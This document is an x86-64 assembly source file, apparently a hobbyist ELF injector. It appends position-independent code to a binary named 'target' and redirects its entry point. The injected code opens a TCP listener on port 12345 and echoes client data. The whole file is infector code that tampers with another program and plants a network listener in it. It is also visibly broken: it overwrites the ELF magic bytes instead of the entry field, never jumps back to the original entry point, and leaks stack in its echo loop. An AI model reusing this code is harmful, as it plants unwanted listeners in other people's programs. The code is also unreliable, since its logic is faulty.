; elf_echo_pic.asm
; Position-Independent Injection TCP Echo Server

section .data
filename db 'target',0
ehdr_buf times 64 db 0
phdr_buf times 56*10 db 0
orig_entry dq 0
inj_offset dq 0

section .text
global _start
_start:
    ; --- open ELF
    mov rax, 2
    lea rdi, [rel filename]
    mov rsi, 2
    xor rdx, rdx
    syscall
    mov r12, rax          ; fd

    ; --- read ELF header
    mov rax, 0
    mov rdi, r12
    lea rsi, [rel ehdr_buf]
    mov rdx, 64
    syscall

    ; save original Entry Point
    mov rax, [ehdr_buf + 24]
    mov [orig_entry], rax

    ; --- read Program Headers, find PF_X
    mov rcx, 10
    xor rbx, rbx
read_phdr:
    cmp rbx, rcx
    je phdr_done
    mov rax, 0
    mov rdi, r12
    lea rsi, [phdr_buf + rbx*56]
    mov rdx, 56
    syscall

    mov rdx, [phdr_buf + rbx*56 + 4]
    test rdx, 1       ; PF_X
    jz next_ph
    mov rax, [phdr_buf + rbx*56 + 8]  ; p_vaddr
    mov rdx, [phdr_buf + rbx*56 + 32] ; p_memsz
    add rax, rdx
    mov [inj_offset], rax
    jmp phdr_done
next_ph:
    inc rbx
    jmp read_phdr
phdr_done:

    ; --- lseek to end
    mov rax, 8
    mov rdi, r12
    xor rsi, rsi
    mov rdx, 2
    syscall

    ; --- write injection code
    lea rsi, [rel inj_code]
    mov rdx, inj_code_end - inj_code
    mov rax, 1
    mov rdi, r12
    syscall

    ; --- change e_entry
    mov rax, [inj_offset]
    mov rdi, r12
    xor rsi, rsi
    xor rdx, rdx
    mov rax, 8
    syscall                 ; lseek 0
    mov rax, 1
    mov rdi, r12
    lea rsi, [rel inj_offset]
    mov rdx, 8
    syscall

    ; --- close file
    mov rax, 3
    mov rdi, r12
    syscall

    ; exit
    mov rax, 60
    xor rdi, rdi
    syscall

; ================== Position-Independent Injection Code ==================
inj_code:
    ; вычисляем адрес кода относительно RIP
    call get_rip
get_rip:
    pop rbx          ; rbx = текущий адрес
    ; ----------------- socket -----------------
    mov rax, 41
    mov rdi, 2       ; AF_INET
    mov rsi, 1       ; SOCK_STREAM
    xor rdx, rdx     ; protocol=0
    syscall
    mov r12, rax     ; sockfd

    ; ----------------- bind -----------------
    sub rsp, 16
    mov word [rsp], 2            ; AF_INET
    mov word [rsp+2], 0x3930     ; порт 12345 (little-endian)
    mov dword [rsp+4], 0         ; INADDR_ANY
    mov rax, 49
    mov rdi, r12
    lea rsi, [rsp]
    mov rdx, 16
    syscall

    ; ----------------- listen -----------------
    mov rax, 50
    mov rdi, r12
    mov rsi, 5
    syscall

accept_loop:
    ; ----------------- accept -----------------
    mov rax, 43
    mov rdi, r12
    xor rsi, rsi
    xor rdx, rdx
    syscall
    mov r13, rax    ; client_fd

echo_loop:
    ; ----------------- read -----------------
    sub rsp, 1024
    mov rax, 0
    mov rdi, r13
    lea rsi, [rsp]
    mov rdx, 1024
    syscall
    test rax, rax
    jz close_client

    ; ----------------- write -----------------
    mov rdi, r13
    mov rsi, rsp
    mov rdx, rax
    mov rax, 1
    syscall
    jmp echo_loop

close_client:
    mov rax, 3
    mov rdi, r13
    syscall
    jmp accept_loop

inj_code_end:

